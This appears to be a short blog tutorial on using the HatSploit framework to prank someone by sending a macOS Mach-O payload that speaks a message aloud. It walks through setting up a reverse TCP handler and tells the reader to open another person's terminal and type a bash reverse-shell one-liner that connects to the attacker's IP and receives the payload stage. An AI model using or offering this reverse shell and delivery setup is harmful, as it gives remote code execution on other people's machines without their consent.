So, yeah, HatSploit is not for trolling, but for learning something new from the vulnerabilities world. Sometimes we want to enjoy something, and why not this time?

## How it Started

HatSploit Framework has a payload named `macos/x64/say`.
This payload provides a macOS x64 Mach-O executable that just says something (funny I think).

So why not use this for trolling?

## Setting Up

First, we need to configure HatSploit to handle tcp connections, for this, we will use `exploit/generic/handler/reverse_tcp`.

```
(hsf)> use exploit/generic/handler/reverse_tcp
(hsf: exploit: Reverse TCP Handler)> set payload macos/x64/say
[i] PAYLOAD ==> macos/x64/say
(hsf: exploit: Reverse TCP Handler)>
```

Payload configured to say `Hello, Friend!`, so let's change it to something more funny.

```
(hsf: exploit: Reverse TCP Handler)> set message 'Stalin Vodka Balalayka'
[i] MESSAGE ==> Stalin Vodka Balalayka
(hsf: exploit: Reverse TCP Handler)>
```

Pretty funny, isn't it? Now, let's start our module in the background `run -j`.

```
(hsf: exploit: Reverse TCP Handler)> run -j
[*] Running module as a background job...
[i] Module started as a background job 0.
 
[*] Starting TCP listener on port 8888...
```

Now open someones terminal and type something like this - `/bin/sh &>/dev/tcp/<ip>/8888 0>&1` to send tcp request.

```
[*] Establishing connection (127.0.0.1:50778 -> 0.0.0.0:8888)...
[*] Sending payload stage (8568 bytes)...
[!] Payload sent but no session was opened.
[+] Exploit module completed!
```